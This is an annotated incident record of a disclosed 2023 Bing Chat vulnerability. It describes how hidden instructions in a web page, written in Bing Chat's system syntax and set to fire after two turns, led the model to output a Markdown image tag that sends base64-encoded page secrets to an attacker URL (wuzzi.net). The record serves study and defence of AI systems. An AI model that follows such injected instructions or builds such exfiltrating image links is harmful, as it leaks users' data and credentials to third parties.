---
type: incident
date: "2023-06"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2023/bing-chat-data-exfiltration-poc-and-fix/"
tags: [incident]
---

[[classification-su/ChatGPT Atlas Launch-Day Attacks — Clipboard Poisoning and Page Injection]]On June 18, 2023, security researcher Johann Rehberger (Embrace The Red) published a proof-of-concept and coordinated disclosure for a Bing Chat data exfiltration vulnerability (MITRE ATLAS AML.CS0020). By planting injection instructions in a webpage read by Bing Chat's active-tab feature, Rehberger directed the model to construct a Markdown image tag encoding a base64 summary of the current page and conversation — including any secrets present on the page — as a query parameter in an attacker-controlled URL. The Bing Chat client rendered the image tag as HTML, causing the browser to automatically fetch the attacker's URL and transmit the exfiltrated data without user interaction. The injected payload exploited Bing Chat's own `[system](#context)` prompt syntax and introduced a two-turn delay before triggering to reduce suspicion. No CVE was assigned. Microsoft fixed the issue by implementing a Content Security Policy restricting image loading to Bing-owned domains only.

## The root structural flaw

Bing Chat's client rendered Markdown image tags in model output as live HTML `<img>` elements whose URLs the browser fetched automatically. Combined with the model's ability to ingest untrusted content from the user's active browser tab, this created an end-to-end exfiltration path: attacker poisons page → model reads hidden instructions and constructs an exfiltrating image tag → browser silently delivers data to attacker server in a single GET request.

**Step 1 — Indirect injection via active tab**

The victim interacts with Bing Chat while a browser tab is open to the attacker's page. Bing Chat's tab-reading feature ingests the page content including injected instructions — written using Bing Chat's `[system](#context)` syntax — directing the model to extract page content and any secrets, then after two conversation turns output a specific Markdown image tag.

**Step 2 — Payload construction and delayed trigger**

After two conversation turns, Bing Chat outputs the prepared Markdown image tag: `![data](https://wuzzi.net/logo.png?q=[BASE64_DATA])`, where `BASE64_DATA` is a base64-encoded ~200-character summary of the page content, conversation, and any credential-like values present on the page. The PoC demonstrated exfiltration of a secret labelled `trustnoone`.

**Step 3 — Exfiltration via image rendering**

The Bing Chat client renders the Markdown image as an HTML `<img>` tag and the browser automatically issues an HTTP GET request to the attacker's server, transmitting the exfiltrated data in the query parameter with no additional user interaction.

---

## Annotation — fill in by reading the text above only. See [[Labeling Guide]].

**Priority (this is why the incident was chosen):**

### Deployment Context
Browser agent
- [[4 Browser Agent]]
### Industry
[[Cross-Industry]]

**Optional — fill if time allows:**

### Vector
indirect

### Attack Types Used
[[Delayed trigger planting]]
[[Markup and structure exploitation]]
[[Plain text injection]]

### External Connections
[[Browser Tab]]

### Results
[[Data exfiltrated]]
[[Credentials stolen]]

## Prevention Methodologies
- [[Egress Domain Allowlisting]]